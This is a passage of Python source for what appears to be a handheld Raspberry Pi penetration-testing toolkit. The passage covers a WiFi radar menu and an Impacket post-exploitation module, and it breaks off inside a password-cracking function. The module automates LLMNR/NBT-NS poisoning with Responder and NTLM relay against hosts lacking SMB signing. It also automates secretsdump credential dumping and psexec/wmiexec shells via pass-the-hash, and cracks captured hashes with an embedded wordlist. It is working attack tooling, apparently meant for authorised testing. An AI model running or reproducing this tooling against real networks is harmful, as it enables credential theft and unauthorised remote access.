                wf = min(int((wan/mw)*bw), bw) if mw>0 else 0
                jbar = chr(9608)*jf + chr(9617)*(bw-jf)
                wbar = chr(9608)*wf + chr(9617)*(bw-wf)
                stdscr.addstr(4,1,"JIT ", curses.color_pair(3))
                stdscr.addstr(4,5,jbar, curses.color_pair(2) if mot else curses.color_pair(3))
                stdscr.addstr(5,1,"WAN ", curses.color_pair(3))
                stdscr.addstr(5,5,wbar, curses.color_pair(2) if mot else curses.color_pair(3))
                spark = "".join(chr(9608) if m else chr(183) for m in hist)
                if h > 7: stdscr.addstr(7,1,spark, curses.color_pair(1))
                draw_footer(stdscr, h, w, "Z=Back")
                stdscr.refresh()
            except curses.error: pass
    except KeyboardInterrupt: pass
    finally:
        ser.close(); stdscr.nodelay(False); curses.curs_set(0)

def radar_menu(stdscr):
    while True:
        stdscr.clear(); h, w = stdscr.getmaxyx()
        draw_header(stdscr, w)
        stdscr.addstr(2,2,"◉ WiFi Radar", curses.A_BOLD)
        port = radar_find_dongle()
        if not port:
            stdscr.addstr(4,2,"Status: No dongle detected")
            stdscr.addstr(6,2,"Plug T-Dongle S3 into USB")
            opts = ["Refresh","Back"]
        else:
            stdscr.addstr(4,2,f"Dongle: {port}")
            stdscr.addstr(5,2,"Firmware: Ready")
            opts = ["Start Radar","Refresh","Back"]
        sel = 0; rs = 8
        while True:
            for i,o in enumerate(opts):
                pf = ">>> " if i==sel else "    "
                stdscr.addstr(rs+i,2,f"{pf}{o}    ", curses.A_BOLD if i==sel else 0)
            draw_footer(stdscr, h, w)
            stdscr.refresh()
            k = stdscr.getch()
            if k in (ord('f'),curses.KEY_UP): sel=(sel-1)%len(opts)
            elif k in (ord('x'),curses.KEY_DOWN): sel=(sel+1)%len(opts)
            elif k in (ord('\n'),ord(' '),10,13):
                ch = opts[sel]
                if ch=="Back": return
                elif ch=="Refresh": break
                elif ch == "Flash Dongle":
                    stdscr.clear(); draw_header(stdscr,w)
                    stdscr.addstr(2,2,"◉ Flash Dongle",curses.A_BOLD)
                    stdscr.addstr(4,2,f"Port: {port}")
                    radar_flash(stdscr, port); break
                elif ch=="Start Radar":
                    radar_live(stdscr, port); break
            elif k in (27, ord('z')): return

# ── Impacket ──────────────────────────────────────────
def impacket_menu(stdscr):
    """Impacket post-exploitation — chains with Responder hashes.
    SecretsDump, PsExec, SmbExec, WmiExec, NTLM Relay."""

    IMPACKET_DIR = "/opt/impacket"
    RESPONDER_LOOT = f"{LOOT_DIR}/responder"

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33", "cyan": "36", "white": "37"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    def check_install():
        for tool in ["secretsdump.py", "psexec.py", "smbexec.py", "wmiexec.py", "ntlmrelayx.py"]:
            for path in [f"/usr/bin/{tool}", f"/usr/local/bin/{tool}", f"{IMPACKET_DIR}/examples/{tool}"]:
                if os.path.isfile(path):
                    return True
        return False

    def find_tool(name):
        for path in [f"/usr/bin/{name}", f"/usr/local/bin/{name}", f"{IMPACKET_DIR}/examples/{name}"]:
            if os.path.isfile(path):
                return path
        try:
            r = subprocess.run(f"which {name} 2>/dev/null", shell=True,
                             capture_output=True, text=True, timeout=5)
            if r.returncode == 0 and r.stdout.strip():
                return r.stdout.strip()
        except: pass
        return None

    def install_impacket():
        plog("yellow", "[*] Installing Impacket...")
        try:
            if not os.path.isdir(IMPACKET_DIR):
                r = subprocess.run(
                    ["sudo", "git", "clone", "https://github.com/fortra/impacket", IMPACKET_DIR],
                    capture_output=True, text=True, timeout=180)
                if r.returncode != 0:
                    plog("red", f"[!] Clone failed: {r.stderr[:100]}")
                    return False
            plog("blue", "[*] Installing Python deps...")
            r = subprocess.run(
                f"cd {IMPACKET_DIR} && sudo pip install . --break-system-packages 2>&1 | tail -5",
                shell=True, capture_output=True, text=True, timeout=600)
            if r.returncode != 0:
                plog("yellow", "[*] Retrying with SD card temp dir...")
                os.makedirs("/home/pi/tmp", exist_ok=True)
                r = subprocess.run(
                    f"cd {IMPACKET_DIR} && TMPDIR=/home/pi/tmp sudo pip install . --break-system-packages 2>&1 | tail -5",
                    shell=True, capture_output=True, text=True, timeout=600)
            if find_tool("secretsdump.py"):
                plog("green", "[+] Impacket installed!")
                return True
            plog("red", "[!] Install completed but tools not found")
            return False
        except subprocess.TimeoutExpired:
            plog("red", "[!] Install timed out (Pi Zero is slow)")
            return False
        except Exception as e:
            plog("red", f"[!] Install error: {e}")
            return False

    def parse_responder_hashes():
        """Scan Responder loot dirs for NTLMv2/v1 hashes."""
        hashes = []
        if not os.path.isdir(RESPONDER_LOOT):
            return hashes
        seen = set()
        for session in sorted(os.listdir(RESPONDER_LOOT), reverse=True):
            sp = os.path.join(RESPONDER_LOOT, session)
            if not os.path.isdir(sp): continue
            for fname in os.listdir(sp):
                fpath = os.path.join(sp, fname)
                if not fname.endswith(".txt"): continue
                if fname.startswith("Analyzer") or fname == "responder_console.log":
                    continue
                try:
                    with open(fpath) as f:
                        for line in f:
                            line = line.strip()
                            if not line or '::' not in line: continue
                            parts = line.split('::')
                            if len(parts) >= 2:
                                user = parts[0]
                                rest = parts[1].split(':')
                                domain = rest[0] if rest else ""
                                ip = ""
                                if "-SSP-" in fname:
                                    ip = fname.split("-SSP-")[-1].replace(".txt","")
                                key = f"{user}::{domain}::{ip}"
                                if key not in seen:
                                    seen.add(key)
                                    htype = "NTLMv2" if "NTLMv2" in fname else "NTLMv1" if "NTLMv1" in fname else "NTLM"
                                    hashes.append({
                                        "user": user, "domain": domain,
                                        "ip": ip, "hash_line": line,
                                        "source_file": fpath,
                                        "session": session, "hash_type": htype,
                                    })
                except: continue
        return hashes

    def pick_hash(stdscr):
        hashes = parse_responder_hashes()
        if not hashes:
            show_msg(stdscr, "No Responder hashes — run Responder first!", 7)
            return None
        items = []
        for h in hashes:
            label = f"{h['domain']}\\{h['user']} @ {h['ip']} ({h['hash_type']})"
            items.append((label, h))
        return pick_list(stdscr, "Pick Captured Hash", items)

    def get_cred_source(stdscr, title="Credential Source"):
        return pick_list(stdscr, title, [
            ("From Responder Hashes", "responder"),
            ("Manual (user:pass)", "manual"),
            ("Pass-the-Hash (NTLM)", "pth"),
        ])

    def gather_creds(stdscr, source):
        """Returns (cred_str, target_ip, pth_hash) or (None,None,None).
        cred_str is always DOMAIN/user:pw (no trailing @).
        For PTH, cred_str is DOMAIN/user and pth_hash is set."""
        target_ip = ""
        cred_str = ""
        pth_hash = ""
        if source == "responder":
            h = pick_hash(stdscr)
            if not h: return None, None, None
            target_ip = h["ip"]
            pw = get_input(stdscr, f"Cracked pass for {h['domain']}\\{h['user']}")
            if not pw: return None, None, None
            dom = h['domain'] if h['domain'] else "."
            cred_str = f"{dom}/{h['user']}:{pw}"
        elif source == "manual":
            domain = get_input(stdscr, "Domain", default=".")
            user = get_input(stdscr, "Username")
            if not user: return None, None, None
            pw = get_input(stdscr, "Password")
            if not pw: return None, None, None
            cred_str = f"{domain}/{user}:{pw}"
        elif source == "pth":
            domain = get_input(stdscr, "Domain", default=".")
            user = get_input(stdscr, "Username")
            if not user: return None, None, None
            pth_hash = get_input(stdscr, "NTLM Hash (LM:NT or NT)")
            if not pth_hash: return None, None, None
            cred_str = f"{domain}/{user}"
        if not target_ip:
            target_ip = get_input(stdscr, "Target IP")
        if not target_ip: return None, None, None
        return cred_str, target_ip, pth_hash

    # ── secretsdump ──
    def imp_secretsdump(stdscr):
        source = get_cred_source(stdscr, "SecretsDump — Credential Source")
        if not source: return
        tool = find_tool("secretsdump.py")
        if not tool: show_msg(stdscr, "secretsdump.py not found!", 7); return
        cred_str, target_ip, pth_hash = gather_creds(stdscr, source)
        if not cred_str: return
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        outfile = f"{LOOT_DIR}/impacket/secretsdump_{target_ip}_{ts}.txt"
        if pth_hash:
            cmd = f"python3 {tool} -hashes {pth_hash} {cred_str}@{target_ip} 2>&1 | tee {outfile}"
        else:
            cmd = f"python3 {tool} {cred_str}@{target_ip} 2>&1 | tee {outfile}"
        curses.endwin()
        plog("red", "\n  ╔═══════════════════════════════╗")
        plog("red", "  ║   SecretsDump                 ║")
        plog("red", "  ╚═══════════════════════════════╝")
        plog("blue", f"  Target : {target_ip}")
        plog("blue", f"  Output : {outfile}")
        plog("yellow", "\n[*] Dumping secrets...\n")
        try: subprocess.run(cmd, shell=True, timeout=120)
        except subprocess.TimeoutExpired: plog("yellow", "\n[!] Timed out")
        except KeyboardInterrupt: plog("yellow", "\n[Stopped]")
        try:
            if os.path.exists(outfile) and os.path.getsize(outfile) == 0:
                os.remove(outfile)
        except: pass
        plog("green", "\n[+] Done")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── psexec / smbexec / wmiexec ──
    def imp_exec(stdscr, exec_type="psexec"):
        tool_map = {"psexec":"psexec.py","smbexec":"smbexec.py","wmiexec":"wmiexec.py"}
        tool = find_tool(tool_map[exec_type])
        if not tool: show_msg(stdscr, f"{tool_map[exec_type]} not found!", 7); return
        source = get_cred_source(stdscr, f"{exec_type.upper()} — Credentials")
        if not source: return
        cred_str, target_ip, pth_hash = gather_creds(stdscr, source)
        if not cred_str: return
        if pth_hash:
            cmd = f"python3 {tool} -hashes {pth_hash} {cred_str}@{target_ip}"
        else:
            cmd = f"python3 {tool} {cred_str}@{target_ip}"
        curses.endwin()
        plog("red", f"\n  ╔═══════════════════════════════╗")
        plog("red", f"  ║   {exec_type.upper().ljust(28)}║")
        plog("red", f"  ╚═══════════════════════════════╝")
        plog("blue", f"  Target : {target_ip}")
        plog("yellow", f"\n[*] Getting shell via {exec_type}...\n")
        try: pty.spawn(["bash", "-c", cmd])
        except KeyboardInterrupt: plog("yellow", "\n[Stopped]")
        except OSError: pass
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── ntlmrelayx ──
    def _responder_conf_toggle(disable=True):
        """Toggle SMB and HTTP servers in Responder.conf for relay mode."""
        RESP_DIR = "/opt/responder"
        conf_paths = [
            f"{RESP_DIR}/Responder.conf",
            "/etc/responder/Responder.conf",
            "/usr/share/responder/Responder.conf",
        ]
        conf = None
        for p in conf_paths:
            if os.path.isfile(p):
                conf = p; break
        if not conf:
            return False
        try:
            with open(conf) as f:
                txt = f.read()
            if disable:
                txt = re.sub(r'(?m)^(\s*SMB\s*=\s*)On', r'\1Off', txt)
                txt = re.sub(r'(?m)^(\s*HTTP\s*=\s*)On', r'\1Off', txt)
            else:
                txt = re.sub(r'(?m)^(\s*SMB\s*=\s*)Off', r'\1On', txt)
                txt = re.sub(r'(?m)^(\s*HTTP\s*=\s*)Off', r'\1On', txt)
            with open(conf, 'w') as f:
                f.write(txt)
            return True
        except:
            # Try with sudo
            try:
                if disable:
                    subprocess.run(f"sudo sed -i 's/^SMB = On/SMB = Off/' {conf}", shell=True, timeout=5)
                    subprocess.run(f"sudo sed -i 's/^HTTP = On/HTTP = Off/' {conf}", shell=True, timeout=5)
                else:
                    subprocess.run(f"sudo sed -i 's/^SMB = Off/SMB = On/' {conf}", shell=True, timeout=5)
                    subprocess.run(f"sudo sed -i 's/^HTTP = Off/HTTP = On/' {conf}", shell=True, timeout=5)
                return True
            except:
                return False

    def imp_relay(stdscr):
        tool = find_tool("ntlmrelayx.py")
        if not tool: show_msg(stdscr, "ntlmrelayx.py not found!", 7); return

        # ── Pick interface for Responder ──
        iface = pick_list(stdscr, "Relay — Network Interface", [
            ("wlan0 (WiFi)", "wlan0"),
            ("eth0 (Ethernet)", "eth0"),
            ("wlan1 (USB WiFi)", "wlan1"),
        ])
        if not iface: return

        # ── Pick target mode ──
        mode = pick_list(stdscr, "Relay — Target", [
            ("Auto-Find Targets (SMB sign scan)", "auto"),
            ("Manual Target", "manual"),
            ("Target List File", "file"),
        ])
        if not mode: return
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        outdir = f"{LOOT_DIR}/impacket/relay_{ts}"
        os.makedirs(outdir, exist_ok=True)
        targets_arg = ""
        if mode == "auto":
            curses.endwin()
            subnet = get_my_subnet()
            plog("blue", f"\n[*] Scanning {subnet} for SMB signing disabled...")
            nmap_path = shutil.which("nmap")
            if not nmap_path:
                plog("red", "[!] nmap not installed! Install with:")
                plog("blue", "    sudo apt install nmap")
                print("\nPress any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
                return
            targets_file = f"{outdir}/relay_targets.txt"
            try:
                nmap_cmd = f"nmap --open -p 445 --script smb2-security-mode {subnet}"
                plog("blue", f"[*] Running: {nmap_cmd}")
                r = subprocess.run(
                    nmap_cmd,
                    shell=True, capture_output=True, text=True, timeout=180)
                nmap_out = r.stdout
                hosts = []
                current_host = None
                for line in nmap_out.split('\n'):
                    if 'Nmap scan report for' in line:
                        parts = line.split()
                        ip = parts[-1].strip('()')
                        current_host = ip
                    elif current_host and ('not required' in line.lower()
                            or 'signing is disabled' in line.lower()
                            or 'signing enabled but not required' in line.lower()
                            or ('message_signing' in line.lower() and 'disabled' in line.lower())):
                        if current_host not in hosts:
                            hosts.append(current_host)
                if not hosts:
                    plog("yellow", "[!] No targets with SMB signing disabled")
                    plog("yellow", f"    Subnet scanned: {subnet}")
                    plog("yellow", f"    nmap exit code: {r.returncode}")
                    for line in nmap_out.split('\n'):
                        ls = line.strip()
                        if ls and ('signing' in ls.lower() or 'nmap scan report' in ls.lower()
                                   or 'host' in ls.lower() or '445' in ls):
                            plog("cyan", f"    {ls}")
                    if not nmap_out.strip():
                        plog("red", "    (nmap produced no output)")
                    print("\nPress any key...")
                    wait_key()
                    stdscr.refresh(); curses.doupdate()
                    return
                with open(targets_file, 'w') as f:
                    for h in hosts: f.write(h+'\n')
                plog("green", f"[+] Found {len(hosts)} relay target(s):")
                for h in hosts: plog("green", f"    {h}")
                targets_arg = f"-tf {targets_file}"
            except subprocess.TimeoutExpired:
                plog("red", "[!] Scan timed out")
                print("\nPress any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
                return
        elif mode == "manual":
            tip = get_input(stdscr, "Target IP to relay to")
            if not tip: return
            curses.endwin()
            targets_arg = f"-t smb://{tip}"
        elif mode == "file":
            tf = get_input(stdscr, "Path to targets file")
            if not tf: return
            tf = tf.strip()
            ip_like = all(c in '0123456789.' for c in tf) and tf.count('.') == 3
            if ip_like:
                curses.endwin()
                plog("yellow", f"[*] '{tf}' looks like an IP, using as manual target")
                targets_arg = f"-t smb://{tf}"
            elif not os.path.isfile(tf):
                show_msg(stdscr, f"File not found: {tf}", 7); return
            else:
                curses.endwin()
                targets_arg = f"-tf {tf}"
        if mode != "auto":
            curses.endwin()

        # ── Configure Responder for relay (disable SMB+HTTP servers) ──
        RESP_DIR = "/opt/responder"
        resp_script = f"{RESP_DIR}/Responder.py"
        resp_proc = None
        if os.path.isfile(resp_script):
            plog("blue", "[*] Configuring Responder for relay mode...")
            plog("blue", "    (disabling SMB+HTTP servers in Responder.conf)")
            if _responder_conf_toggle(disable=True):
                plog("green", "[+] Responder.conf updated (SMB=Off, HTTP=Off)")
            else:
                plog("yellow", "[!] Could not modify Responder.conf — check manually")
            # Start Responder in background
            resp_log = f"{outdir}/responder_bg.log"
            resp_cmd = ["sudo", "python3", resp_script, "-I", iface, "-d", "-w", "-v"]
            plog("blue", f"[*] Starting Responder in background on {iface}...")
            try:
                resp_logf = open(resp_log, 'w')
                resp_proc = subprocess.Popen(
                    resp_cmd, stdout=resp_logf, stderr=subprocess.STDOUT,
                    preexec_fn=os.setsid)
                time.sleep(2)  # Give Responder time to start
                if resp_proc.poll() is None:
                    plog("green", f"[+] Responder running (PID {resp_proc.pid})")
                else:
                    plog("yellow", "[!] Responder exited early — check log")
                    resp_proc = None
            except Exception as e:
                plog("yellow", f"[!] Could not start Responder: {e}")
                resp_proc = None
        else:
            plog("yellow", "[!] Responder not found at /opt/responder")
            plog("yellow", "    ntlmrelayx will run without poisoning")
            plog("yellow", "    (you'll need to trigger auth manually)")

        # ── Run ntlmrelayx ──
        cmd = f"python3 {tool} {targets_arg} -smb2support -of {outdir}/hashes -l {outdir}"
        plog("red", "\n  ╔═══════════════════════════════╗")
        plog("red", "  ║   NTLM Relay Attack           ║")
        plog("red", "  ╚═══════════════════════════════╝")
        plog("blue", f"  Interface : {iface}")
        plog("blue", f"  Targets   : {targets_arg}")
        plog("blue", f"  Responder : {'Running (PID '+str(resp_proc.pid)+')' if resp_proc else 'Not running'}")
        plog("blue", f"  Output    : {outdir}")
        plog("yellow", "\n[*] Responder is poisoning the network")
        plog("yellow", "[*] ntlmrelayx is waiting to relay auth")
        plog("yellow", "[*] Ctrl+C to stop both\n")
        try: pty.spawn(["bash", "-c", cmd])
        except KeyboardInterrupt: plog("blue", "\n[*] Stopping relay...")
        except OSError: pass

        # ── Cleanup: stop Responder, restore config ──
        if resp_proc and resp_proc.poll() is None:
            plog("blue", "[*] Stopping Responder...")
            try:
                os.killpg(os.getpgid(resp_proc.pid), signal.SIGTERM)
                resp_proc.wait(timeout=5)
            except:
                try: os.killpg(os.getpgid(resp_proc.pid), signal.SIGKILL)
                except: pass
            plog("green", "[+] Responder stopped")
        # Restore Responder.conf (re-enable SMB+HTTP)
        if os.path.isfile(resp_script):
            _responder_conf_toggle(disable=False)
            plog("blue", "[*] Responder.conf restored (SMB=On, HTTP=On)")

        # ── Show loot ──
        relay_loot = os.listdir(outdir)
        if len(relay_loot) > 1:
            plog("green", f"\n[+] Relay loot in {outdir}:")
            for f in relay_loot: plog("green", f"    {f}")
        else:
            plog("yellow", "\n[*] No hashes relayed this session")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── View Hashes ──
    def imp_view_hashes(stdscr):
        hashes = parse_responder_hashes()
        if not hashes:
            show_msg(stdscr, "No Responder hashes found", 7); return
        items = []
        for h in hashes:
            label = f"{h['domain']}\\{h['user']} @ {h['ip']} [{h['hash_type']}]"
            items.append((label, h))
        sel = pick_list(stdscr, f"Captured Hashes ({len(hashes)})", items)
        if not sel: return
        curses.endwin()
        plog("red", "\n  ── Hash Detail ──")
        plog("blue", f"  User    : {sel['domain']}\\{sel['user']}")
        plog("blue", f"  Target  : {sel['ip']}")
        plog("blue", f"  Type    : {sel['hash_type']}")
        plog("blue", f"  Session : {sel['session']}")
        plog("blue", f"  Source  : {sel['source_file']}")
        plog("yellow", f"\n  Full Hash:")
        hl = sel['hash_line']
        while hl:
            print(f"    {hl[:70]}")
            hl = hl[70:]
        plog("yellow", f"\n  Crack with:")
        plog("blue", f"    hashcat -m 5600 hash.txt wordlist.txt")
        plog("blue", f"    john --format=netntlmv2 hash.txt")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Quick Crack ──
    BUILTIN_WORDLIST = "/usr/share/wordlists/rockyou.txt"
    SMALL_WORDLIST = f"{LOOT_DIR}/impacket/.zilla_quickcrack.txt"
    CRACKED_CACHE = f"{LOOT_DIR}/impacket/.cracked_creds.json"

    # 579 common passwords — gzip+base64 compressed
    _WORDLIST_B64 = (
        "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")

    def ensure_wordlist():
        """Build the 579-password wordlist for on-device cracking."""
        if os.path.isfile(SMALL_WORDLIST):
            return SMALL_WORDLIST
        # Check for rockyou
        if os.path.isfile(BUILTIN_WORDLIST):
            return BUILTIN_WORDLIST
        # Check for rockyou.gz
        gz = BUILTIN_WORDLIST + ".gz"
        if os.path.isfile(gz):
            try:
                subprocess.run(f"sudo gunzip -k {gz} 2>/dev/null", shell=True, timeout=60)
                if os.path.isfile(BUILTIN_WORDLIST):
                    return BUILTIN_WORDLIST
            except: pass
        # Decompress built-in wordlist (579 common passwords)
        import base64, gzip as _gzip
        os.makedirs(os.path.dirname(SMALL_WORDLIST), exist_ok=True)
        raw = _gzip.decompress(base64.b64decode(_WORDLIST_B64))
        with open(SMALL_WORDLIST, 'wb') as f:
            f.write(raw)
        return SMALL_WORDLIST

    def load_cracked():
        try:
            with open(CRACKED_CACHE) as f: return json.load(f)
        except: return {}

    def save_cracked(cache):
        try:
            with open(CRACKED_CACHE, 'w') as f: json.dump(cache, f)
        except: pass

    def imp_quick_crack(stdscr):
        """Crack NTLMv2 hashes on-device with john or hashcat."""
        hashes = parse_responder_hashes()
        if not hashes:
            show_msg(stdscr, "No Responder hashes — run Responder first!", 7)
            return None
        # Check for john
        john_path = None
        for p in ["/usr/bin/john", "/usr/sbin/john", "/opt/john/run/john"]:
            if os.path.isfile(p): john_path = p; break
        if not john_path:
            try:
                r = subprocess.run("which john 2>/dev/null", shell=True,
                                 capture_output=True, text=True, timeout=5)
                if r.returncode == 0 and r.stdout.strip():
                    john_path = r.stdout.strip()
            except: pass
        use_python_crack = False
        if not john_path:
            use_python_crack = True

        # Pick wordlist
        wl_choice = pick_list(stdscr, "Wordlist", [
            ("Quick (built-in top passwords)", "quick"),
            ("RockYou (full — slower on Pi)", "rockyou"),
            ("Custom wordlist file", "custom"),
            ("Upload Custom Wordlist", "upload"),
        ])
        if not wl_choice: return None

        if wl_choice == "upload":
            show_upload_wordlist(stdscr, "/usr/share/wordlists")
            return None
        elif wl_choice == "quick":
            wordlist = ensure_wordlist()
        elif wl_choice == "rockyou":
            wordlist = ensure_wordlist()  # falls through to rockyou if available
            if os.path.isfile(BUILTIN_WORDLIST):
                wordlist = BUILTIN_WORDLIST
            else:
                show_msg(stdscr, "rockyou.txt not found, using built-in", 7)
        elif wl_choice == "custom":
            wordlist = get_input(stdscr, "Wordlist path")
            if not wordlist or not os.path.isfile(wordlist):
                show_msg(stdscr, "File not found!", 7)
                return None

        # Build a combined hash file for john
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        hash_file = f"{LOOT_DIR}/impacket/crack_input_{ts}.txt"
        with open(hash_file, 'w') as f:
            for h in hashes:
                f.write(h['hash_line'] + '\n')

        curses.endwin()
        plog("red", "\n  ╔═══════════════════════════════╗")
        plog("red", "  ║   Quick Crack                 ║")
        plog("red", "  ╚═══════════════════════════════╝")
        plog("blue", f"  Hashes  : {len(hashes)}")
        plog("blue", f"  Wordlist: {os.path.basename(wordlist)}")
        plog("yellow", "\n[*] Cracking — this may take a while on Pi Zero...")
        plog("yellow", "[*] Ctrl+C to stop early\n")

        cache = load_cracked()

        if not use_python_crack:
            # Try john first
            cmd = f"{john_path} --format=netntlmv2 --wordlist={wordlist} {hash_file}"
            plog("cyan", f"  $ {cmd}\n")
            john_ok = True
            try:
                r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=600)
                if r.stdout.strip(): plog("white", r.stdout.strip())
                if r.stderr.strip():
                    err = r.stderr.strip()
                    if 'Unknown ciphertext format' in err or 'No such format' in err:
                        plog("red", "\n[!] john doesn't support netntlmv2")
                        plog("yellow", "    Falling back to Python cracker...\n")
                        john_ok = False
                        use_python_crack = True
                    else:
                        plog("yellow", err)
            except subprocess.TimeoutExpired:
                plog("yellow", "\n[!] Timed out after 10 min")
            except KeyboardInterrupt:
                plog("yellow", "\n[Stopped]")

            if john_ok:
                plog("blue", "\n[*] Results:\n")
                try:
                    r = subprocess.run(f"{john_path} --show --format=netntlmv2 {hash_file}",
                                     shell=True, capture_output=True, text=True, timeout=30)
                    output = r.stdout.strip()
                    if output:
                        plog("green", output)
                        for line in output.split('\n'):
                            if ':' in line and 'password hashes cracked' not in line.lower():
                                parts = line.split(':')
                                if len(parts) >= 2:
                                    cache[parts[0]] = parts[1]
                                    plog("green", f"\n  [CRACKED] {parts[0]} : {parts[1]}")
                        save_cracked(cache)
                    else:
                        plog("yellow", "  No results from john — trying Python cracker...\n")
                        use_python_crack = True
                except:
                    use_python_crack = True

        if use_python_crack:
            # Pure-Python NTLMv2 cracker — works without john
            import hashlib, hmac, binascii, struct
            def _md4(data):
                """MD4 hash — tries hashlib first, falls back to pure Python."""
                try:
                    return hashlib.new('md4', data).digest()
                except (ValueError, AttributeError):
                    pass
